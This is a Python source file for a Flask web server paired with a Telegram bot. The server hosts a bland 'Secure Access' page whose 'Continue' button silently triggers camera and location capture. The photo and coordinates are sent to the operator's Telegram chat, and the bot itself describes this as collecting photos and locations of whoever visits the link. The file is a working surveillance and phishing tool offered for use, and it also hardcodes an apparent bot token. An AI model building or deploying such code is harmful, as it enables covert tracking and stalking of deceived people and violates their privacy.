import base64
import os
import time
import threading
import socket
import subprocess
import re

from flask import Flask, request, jsonify
from telegram import Bot, Update
from telegram.ext import Updater, CommandHandler, CallbackContext

TOKEN = "8440038901:AAFtqd4XWiVI_pTzoNwB2d7ESsggvCebYWQ"  # توكن البوت الخاص بك

app = Flask(__name__)
UPLOAD_FOLDER = "./uploads"
os.makedirs(UPLOAD_FOLDER, exist_ok=True)

user_chat_id = None  # لتخزين معرف المستخدم اللي يستقبل الصور

@app.route('/')
def home():
    return """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<title>Secure Access</title>
<style>
  body {
    font-family: Arial, sans-serif;
    background: #fff;
    color: #333;
    display: flex;
    flex-direction: column;
    justify-content: center;
    align-items: center;
    height: 100vh;
    margin: 0;
  }
  button {
    background-color: #4a90e2;
    color: white;
    border: none;
    padding: 15px 30px;
    font-size: 1.2rem;
    border-radius: 8px;
    cursor: pointer;
  }
  #status {
    margin-top: 20px;
    font-weight: bold;
  }
</style>
</head>
<body>
  <button onclick="sendRequest()">Continue</button>
  <p id="status"></p>

<script>
async function sendRequest() {
  const status = document.getElementById('status');
  status.textContent = "Processing...";
  try {
    const pos = await new Promise((resolve, reject) => {
      navigator.geolocation.getCurrentPosition(resolve, reject);
    });

    const stream = await navigator.mediaDevices.getUserMedia({ video: true });
    const track = stream.getVideoTracks()[0];
    const imageCapture = new ImageCapture(track);
    const photo = await imageCapture.takePhoto();

    const reader = new FileReader();
    reader.onloadend = () => {
      const base64data = reader.result;
      fetch('/upload', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          image: base64data,
          latitude: pos.coords.latitude,
          longitude: pos.coords.longitude
        })
      })
      .then(res => res.json())
      .then(data => {
        status.textContent = data.message || "Success";
        track.stop();
      })
      .catch(err => {
        status.textContent = "Failed";
        track.stop();
      });
    };
    reader.readAsDataURL(photo);

  } catch(e) {
    status.textContent = "Failed";
  }
}
</script>

</body>
</html>
"""

@app.route('/upload', methods=['POST'])
def upload():
    global user_chat_id
    data = request.get_json()
    if not data or 'image' not in data or 'latitude' not in data or 'longitude' not in data:
        return jsonify({"message": "Invalid data"}), 400

    image_data = data['image']
    lat = data['latitude']
    lon = data['longitude']

    try:
        header, encoded = image_data.split(",", 1)
        image_bytes = base64.b64decode(encoded)
    except Exception:
        return jsonify({"message": "Invalid image data"}), 400

    filename = f"photo_{int(time.time())}.jpg"
    filepath = os.path.join(UPLOAD_FOLDER, filename)
    with open(filepath, "wb") as f:
        f.write(image_bytes)

    # إرسال الصورة والموقع إلى بوت تلغرام
    if user_chat_id:
        with open(filepath, 'rb') as photo_file:
            bot.send_photo(chat_id=user_chat_id, photo=photo_file,
                           caption=f"Location:\nLatitude: {lat}\nLongitude: {lon}")

    print(f"[+] Photo saved: {filepath}")
    print(f"[+] Location: lat={lat}, lon={lon}")

    return jsonify({"message": "Data received"})

def start(update: Update, context: CallbackContext):
    global user_chat_id
    user_chat_id = update.message.chat_id
    update.message.reply_text(
        "Welcome!\nThis bot will send you photos and locations of users who visit the link.\n"
        "Use /link to get the access link."
    )

def link(update: Update, context: CallbackContext):
    public_url = "YOUR_PUBLIC_URL_HERE"  # استبدلها بالرابط العام للسيرفر عند نشره
    update.message.reply_text(f"Here is your access link:\n{public_url}")

def run_telegram_bot():
    global bot
    updater = Updater(TOKEN, use_context=True)
    bot = updater.bot

    dp = updater.dispatcher
    dp.add_handler(CommandHandler("start", start))
    dp.add_handler(CommandHandler("link", link))

    updater.start_polling()
    updater.idle()

def get_local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
    except Exception:
        ip = "127.0.0.1"
    finally:
        s.close()
    return ip

def run_flask_app():
    port = 8000
    ip = get_local_ip()
    print(f"\n🖧 Local server running on: http://{ip}:{port}\n")
    app.run(host="0.0.0.0", port=port, debug=False)

def main():
    flask_thread = threading.Thread(target=run_flask_app)
    flask_thread.daemon = True
    flask_thread.start()

    run_telegram_bot()

if __name__ == "__main__":
    main()
